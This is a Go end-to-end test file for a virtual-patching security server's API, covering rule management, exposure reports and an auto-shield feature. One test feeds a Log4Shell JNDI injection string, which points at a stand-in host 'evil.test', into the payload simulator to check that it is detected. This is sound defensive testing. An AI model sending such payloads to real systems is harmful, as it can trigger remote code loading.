package main

import (
	"bytes"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"testing"

	"github.com/gin-gonic/gin"

	"sentinel/pkg/agent/posture"
	"sentinel/pkg/common"
	"sentinel/pkg/server/enrichment"
	"sentinel/pkg/server/fleet"
	"sentinel/pkg/server/vpatch"
)

func TestVPatchAPI_EndToEnd(t *testing.T) {
	gin.SetMode(gin.TestMode)
	dir := t.TempDir()

	mgr := vpatch.NewManager(dir)
	kev := vpatch.NewKEVClient(dir, "", nil)
	fleetMgr := fleet.NewManager(dir)
	_ = fleetMgr.SetInventory(fleet.CachedInventory{
		HostID:   "srv-01",
		Hostname: "app01",
		OS:       "linux",
		Packages: []posture.PackageInfo{
			{Name: "apache2", Version: "2.4.49"},
		},
	})

	vs := NewVPatchServer(mgr, kev, fleetMgr, NewAgentStreamManager(), nil)
	router := gin.New()
	api := router.Group("/api/v1")
	vs.SetupRoutes(api)

	// 1. Status endpoint.
	w := httptest.NewRecorder()
	req, _ := http.NewRequest(http.MethodGet, "/api/v1/vpatch/status", nil)
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("GET /status returned %d: %s", w.Code, w.Body.String())
	}

	// 2. Rules list includes built-ins.
	w = httptest.NewRecorder()
	req, _ = http.NewRequest(http.MethodGet, "/api/v1/vpatch/rules", nil)
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("GET /rules returned %d: %s", w.Code, w.Body.String())
	}
	var listResp struct {
		Count int `json:"count"`
	}
	_ = json.Unmarshal(w.Body.Bytes(), &listResp)
	if listResp.Count < 10 {
		t.Fatalf("expected >= 10 built-in rules, got %d", listResp.Count)
	}

	// 3. Payload simulator detects Log4Shell.
	testBody, _ := json.Marshal(map[string]interface{}{
		"rule_id": "vp-cve-2021-44228-log4shell",
		"method":  "GET",
		"uri":     "/api/login",
		"headers": map[string]string{"User-Agent": "${jndi:ldap://evil.test/x}"},
	})
	w = httptest.NewRecorder()
	req, _ = http.NewRequest(http.MethodPost, "/api/v1/vpatch/test", bytes.NewReader(testBody))
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("POST /test returned %d: %s", w.Code, w.Body.String())
	}
	var testResp vpatch.TestResult
	_ = json.Unmarshal(w.Body.Bytes(), &testResp)
	if !testResp.Matched {
		t.Fatalf("expected payload simulator match, got %+v", testResp)
	}

	// 4. Create custom rule, update it, and delete it.
	newRule := common.VirtualPatchRule{
		Name:     "Custom ERP Shield",
		CVEID:    "CVE-2026-1234",
		Severity: "critical",
		Category: "http_waf",
		Enabled:  true,
		Mode:     "enforce",
		HTTPShield: &common.HTTPShieldConfig{
			Patterns: []common.HTTPPatternRule{
				{ID: "p1", Name: "Admin Bypass", Target: "uri", MatchType: "contains", Pattern: "/internal/exec"},
			},
		},
	}
	raw, _ := json.Marshal(newRule)
	w = httptest.NewRecorder()
	req, _ = http.NewRequest(http.MethodPost, "/api/v1/vpatch/rules", bytes.NewReader(raw))
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusCreated {
		t.Fatalf("POST /rules returned %d: %s", w.Code, w.Body.String())
	}
	var createdResp struct {
		Rule common.VirtualPatchRule `json:"rule"`
	}
	_ = json.Unmarshal(w.Body.Bytes(), &createdResp)

	// Delete custom rule.
	w = httptest.NewRecorder()
	req, _ = http.NewRequest(http.MethodDelete, "/api/v1/vpatch/rules/"+createdResp.Rule.ID, nil)
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("DELETE /rules/:id returned %d: %s", w.Code, w.Body.String())
	}

	// 5. Exposure report flags apache2 against built-in shield.
	w = httptest.NewRecorder()
	req, _ = http.NewRequest(http.MethodGet, "/api/v1/vpatch/exposure", nil)
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("GET /exposure returned %d: %s", w.Code, w.Body.String())
	}
	var expResp vpatch.ExposureReport
	_ = json.Unmarshal(w.Body.Bytes(), &expResp)
	if expResp.TotalFindings == 0 {
		t.Fatalf("expected apache2 exposure finding, got %+v", expResp)
	}
}

func TestAutoShieldAPI_EndToEnd(t *testing.T) {
	gin.SetMode(gin.TestMode)
	dir := t.TempDir()

	mgr := vpatch.NewManager(dir)
	kev := vpatch.NewKEVClient(dir, "", nil)
	fleetMgr := fleet.NewManager(dir)
	_ = fleetMgr.SetInventory(fleet.CachedInventory{
		HostID:   "debian13-127215c440dc",
		Hostname: "debian13",
		OS:       "linux",
		Packages: []posture.PackageInfo{
			{Name: "dash", Version: "0.5.12-12", Ecosystem: "Debian", Source: "dpkg"},
			{Name: "accountsservice", Version: "23.13.9-7", Ecosystem: "Debian", Source: "dpkg"},
			{Name: "libssl3t64", Version: "3.5.0-1", Ecosystem: "Debian", Source: "dpkg"},
		},
		Vulnerabilities: []enrichment.PackageVulnerability{
			{Package: "dash", Version: "0.5.12-12", Ecosystem: "Debian", VulnIDs: []string{"DEBIAN-CVE-2026-102473"}},
			{Package: "accountsservice", Version: "23.13.9-7", Ecosystem: "Debian", VulnIDs: []string{"DEBIAN-CVE-2025-9001"}},
			{Package: "libssl3t64", Version: "3.5.0-1", Ecosystem: "Debian", VulnIDs: []string{"DEBIAN-CVE-2025-1111"}},
		},
	})

	vs := NewVPatchServer(mgr, kev, fleetMgr, NewAgentStreamManager(), nil)
	router := gin.New()
	api := router.Group("/api/v1")
	vs.SetupRoutes(api)

	body, _ := json.Marshal(map[string]interface{}{"mode": "enforce"})
	w := httptest.NewRecorder()
	req, _ := http.NewRequest(http.MethodPost, "/api/v1/vpatch/auto-shield/debian13-127215c440dc", bytes.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("POST /auto-shield returned %d: %s", w.Code, w.Body.String())
	}
	var shieldResp vpatch.AutoShieldResult
	if err := json.Unmarshal(w.Body.Bytes(), &shieldResp); err != nil {
		t.Fatalf("decode auto-shield response failed: %v", err)
	}
	if shieldResp.PatchRequiredPackages != 1 || shieldResp.ShieldedPackages != 2 || shieldResp.CreatedRules != 2 {
		t.Fatalf("expected 1 patch_required, 2 shielded packages and 2 rules, got %+v", shieldResp)
	}

	// Verify exposure report shows 1 exposed (dash requires OS patch) and >=2 shielded.
	w = httptest.NewRecorder()
	req, _ = http.NewRequest(http.MethodGet, "/api/v1/vpatch/exposure", nil)
	router.ServeHTTP(w, req)
	var expResp vpatch.ExposureReport
	_ = json.Unmarshal(w.Body.Bytes(), &expResp)
	if expResp.TotalExposed != 1 || expResp.TotalShielded < 2 {
		t.Fatalf("expected 1 exposed (dash) and >=2 shielded after auto-shield, got %+v", expResp)
	}
}
